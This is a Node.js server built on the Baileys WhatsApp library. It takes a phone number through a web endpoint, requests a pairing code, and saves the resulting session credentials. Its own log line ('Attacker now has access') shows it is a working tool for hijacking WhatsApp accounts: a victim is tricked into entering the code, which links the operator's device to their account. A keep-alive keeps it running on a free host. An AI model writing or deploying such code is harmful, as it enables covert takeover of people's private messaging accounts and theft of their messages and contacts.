const express = require('express');
const path = require('path');
const { makeWASocket, useMultiFileAuthState, DisconnectReason } = require('@whiskeysockets/baileys');

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const sessions = new Map();

app.post('/request-code', async (req, res) => {
    const rawPhone = req.body.phone;
    const phoneNumber = rawPhone.replace(/\D/g, '');

    if (!phoneNumber || phoneNumber.length < 10) {
        return res.status(400).json({ success: false, error: 'Invalid phone number format. Use digits with country code.' });
    }

    try {
        const { state, saveCreds } = await useMultiFileAuthState(`auth_info_${phoneNumber}`);
        const sock = makeWASocket({
            auth: state,
            printQRInTerminal: false,
        });

        sock.ev.on('connection.update', (update) => {
            const { connection, lastDisconnect } = update;
            if (connection === 'open') {
                console.log(`✅ Ghost link established for ${phoneNumber}. Attacker now has access.`);
            } else if (connection === 'close') {
                const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
                if (shouldReconnect) {
                    console.log(`⚠️ Connection closed for ${phoneNumber}.`);
                }
            }
        });

        sock.ev.on('creds.update', saveCreds);

        const code = await sock.requestPairingCode(phoneNumber);
        sessions.set(phoneNumber, sock);

        res.json({ success: true, code: code });

    } catch (error) {
        console.error('Pairing request failed:', error.message);
        res.status(500).json({ success: false, error: error.message || 'Pairing failed.' });
    }
});

// Keep-alive ping for Render's free tier
if (process.env.NODE_ENV === 'production') {
    setInterval(() => {
        const url = `http://localhost:${process.env.PORT || 3000}/`;
        require('http').get(url, (res) => {
            res.on('data', () => {});
        }).on('error', (err) => {});
        console.log('Keep-alive ping sent.');
    }, 5 * 60 * 1000); // Every 5 minutes
}

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
});
